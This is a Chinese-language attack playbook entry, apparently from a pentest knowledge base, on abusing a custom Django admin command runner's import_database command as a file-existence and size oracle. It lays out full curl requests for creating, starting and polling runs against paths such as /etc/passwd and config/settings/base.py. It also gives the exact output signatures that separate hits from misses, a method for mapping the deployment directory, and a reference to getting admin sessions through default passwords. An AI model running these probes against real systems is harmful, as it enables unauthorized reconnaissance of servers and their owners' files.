# Django admin 管理命令运行器：import_database --input 文件存在性/大小 oracle

## 适用面

存在「管理命令运行器」的自研 Django admin（/admin/commands/，把 management command 的
create → start → poll 拆成三个 API）。任何以文件路径为参数、且会把路径/大小写进 stdout 的
management command 都可当 oracle 复用；本例为 import_database。

**本质是 info-leak，不是任意文件读。**

## 前置条件

1. 已取得该 Django admin 会话（sessionid + csrftoken）。开发/预览环境常见默认口令，
   同目标取会话手法见同类条目 kb id=981（判据：POST /admin/login/ → 302 /admin/）。
2. 能直连目标；本机有系统代理时 curl 必须 `--noproxy '*'`（否则代理页/502 污染判据）。
3. 先 `GET /admin/commands/` 读命令清单与参数名，不要猜。

## 三段式请求

```bash
HOST=...        # 目标主机
CSRF=...        # csrftoken 的 Cookie 值，同时作为 X-CSRFToken 头
# cj.txt: 存有 sessionid / csrftoken 的 cookie jar

# ① 建命令（参数直通 management command，无路径白名单）
curl -s --noproxy '*' -b cj.txt \
  -X POST "https://$HOST/admin/commands/api/create/import_database/" \
  -H "X-CSRFToken: $CSRF" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "input=/etc/passwd" \
  --data-urlencode "batch_size=1000"
# → HTTP 200 {"run_id": 145, "status": "pending", "needs_approval": false}

# ② 启动（命令在 pod 内同步跑）
curl -s --noproxy '*' -b cj.txt \
  "https://$HOST/admin/commands/api/run/145/start/"
# → 200  Starting command...

# ③ 循环轮询直到 offset 不再前进
curl -s --noproxy '*' -b cj.txt \
  "https://$HOST/admin/commands/api/run/145/poll/?offset=0"
```

## 判据（阳性 / 阴性）

### 存在 + 非 JSON 文本文件（阳性）

```
… Importing database from: /etc/passwd
File size: 0.00 MB
Using fast bulk import (batch size: 1000)...
Loading JSON file...
CommandError: Error importing database: Expecting value: line 1 column 1 (char 0)
… Exit code: 1
```

- `Importing database from: <path>` + `File size: <x.xx> MB` = 命中，路径确实存在可读。
- 随后 JSON 解析报错的 **line/column** 可侧面印证文件前缀形态
  （例：`Extra data: line 1 column 3 (char 2) 对应 "from" 前缀；`Expecting value` 对应 `from :` 之外的非 JSON 起始）。

### 不存在（阴性）

```
CommandError: File not found: /tmp/zzz_nope_20357
… Exit code: 1
```

两态输出稳定、互斥，可直接当 oracle。

## 相对路径 = 定位工作目录

```
input=config/settings/base.py
→ Importing database from: config/settings/base.py
  File size: 0.32 MB
  CommandError: Error importing database: Extra data: line 1 column 3 (char 2)
```

相对路径以进程 cwd 为基准（本例 pod 内 cwd=/code），用「已知绝对路径 vs 相对路径」交叉
即可确认部署根，再据此枚举 settings/、manage.py、venv 等位置。大小是两位数 MB 的粗粒度值，
只能做量级比较（判 <=10KB / ~数百KB / >1MB 三档比较可靠）。

## 失败 / 误判排查

| 现象 | 原因 |
|---|---|
| poll 返回 302 → /admin/login/ | 会话失效，重登换 cookie |
| POST create 403 / CSRF 校验失败 | 缺 X-CSRFToken 头或 token 不是当前 cookie 的值 |
| create 200 但 run 404 | run_id 属于别的会话，或需要 reviewer 权限 |
| needs_approval=true | 该命令走审批流，无法直接 start |
| 报 IsADirectoryError 一类 | 传的是目录，也算"存在"阳性，但没有大小 |

## 边界：不要升级成任意文件读

- 所有解析错误只回显**位置**，不回显内容；
- `--use-loaddata` 变体会按 basename 在同目录找 fixture：
  `input=/etc/passwd` → `No fixture named 'passwd' found.`，同样不给内容；
- 若命令清单里存在会打印正文的命令（cat / grep / dumpdata / shell 一类），那才是内容通道，
  需单独验证并单独入库，别把本条当任意文件读写。
